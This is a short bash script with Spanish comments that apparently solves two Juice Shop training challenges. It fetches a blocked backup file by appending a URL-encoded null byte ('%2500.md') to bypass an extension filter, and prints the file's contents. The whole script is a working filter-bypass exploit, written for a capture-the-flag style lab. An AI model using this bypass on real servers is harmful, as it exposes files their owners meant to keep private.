#!/usr/bin/env bash
# Null byte: descarga de un archivo con extensión bloqueada
source "$(dirname "$0")/lib.sh"
echo "CONTROL /ftp/package.json.bak          -> $(codigo "$BASE/ftp/package.json.bak")"
echo "ATAQUE  /ftp/package.json.bak%2500.md  -> $(codigo "$BASE/ftp/package.json.bak%2500.md")"
echo "CONTENIDO $(req "$BASE/ftp/package.json.bak%2500.md" | jq -c '{name,version}')"
reto "Poison Null Byte"
reto "Forgotten Developer Backup"
